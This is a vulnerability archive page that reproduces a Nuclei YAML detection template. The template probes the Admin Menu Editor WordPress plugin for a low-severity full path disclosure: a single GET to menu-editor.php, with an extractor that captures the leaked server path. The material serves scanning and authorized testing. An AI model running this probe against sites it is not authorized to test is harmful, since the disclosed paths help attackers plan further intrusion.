---
title: 'wp-admin-menu-editor-fpd: Admin Menu Editor - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: ''
product: wp-admin-menu-editor-fpd
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-admin-menu-editor-fpd.yaml
biupoc_url: https://poc.biu.life/ti/mlkwHOrOWmxlT4GmEeBSptAIWeuDNVTvwLym7iAX3P3VNXUjbXYxv33kICGZHvXal4fSRIf43nchy6IJOsxNEv_It_i9883LcOGI49oA2goORHw
references:
- https://pentest-tools.com/vulnerabilities-exploits/admin-menu-editor-full-path-disclosure_28529
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-admin-menu-editor-fpd.yaml
- https://cve.imfht.com/poc_detail/6af2452b99039c9245438cb9e99cb3c06ac7bda4
- https://wordpress.org/plugins/admin-menu-editor/
- https://is-sec.org/cc/archive/index.php/t-19030.html
---

# wp-admin-menu-editor-fpd: Admin Menu Editor - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mlkwHOrOWmxlT4GmEeBSptAIWeuDNVTvwLym7iAX3P3VNXUjbXYxv33kICGZHvXal4fSRIf43nchy6IJOsxNEv_It_i9883LcOGI49oA2goORHw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp-admin-menu-editor-fpd
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Admin Menu Editor WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.

## PoC

```yaml
id: wp-admin-menu-editor-fpd

info:
  name: Admin Menu Editor - Full Path Disclosure
  author: theamanrawat
  severity: low
  description: |
    Admin Menu Editor WordPress plugin contains a full path disclosure vulnerability due to improper access restrictions in its source files, allowing unauthenticated attackers to retrieve full server paths and aiding exploitation.
  impact: |
    Attackers can obtain server file paths, aiding in further exploitation of the website.
  reference:
    - https://wordpress.org/plugins/admin-menu-editor/
  metadata:
    verified: true
    max-requests: 1
    public-www: "/wp-content/plugins/admin-menu-editor/"
  tags: debug,wordpress,wp,wp-plugin,admin-menu-editor,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/admin-menu-editor/menu-editor.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Fatal error", "undefined function", "wp-content/plugins/admin-menu-editor/menu-editor.php")'
        condition: and

    extractors:
      - type: regex
        name: disclosed-path
        group: 0
        regex:
          - '([A-Za-z]:\\[^\s<>"]+|/[^\s<>"]+)wp-content/plugins/admin-menu-editor/menu-editor\.php'
# digest: 4a0a00473045022100a79908d27b9b12bf951638e774b7f260f4ca8fae0e00d9e62e449c68a913142f02203950dd65175e02b4e1ec40dfffc374dfbaf8609334066d2d5049ef02c14a17da:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-admin-menu-editor-fpd-admin-menu-editor-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-admin-menu-editor-fpd-admin-menu-editor-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-admin-menu-editor-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/admin-menu-editor-full-path-disclosure_28529
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-admin-menu-editor-fpd.yaml
- https://cve.imfht.com/poc_detail/6af2452b99039c9245438cb9e99cb3c06ac7bda4
- https://wordpress.org/plugins/admin-menu-editor/
- https://is-sec.org/cc/archive/index.php/t-19030.html
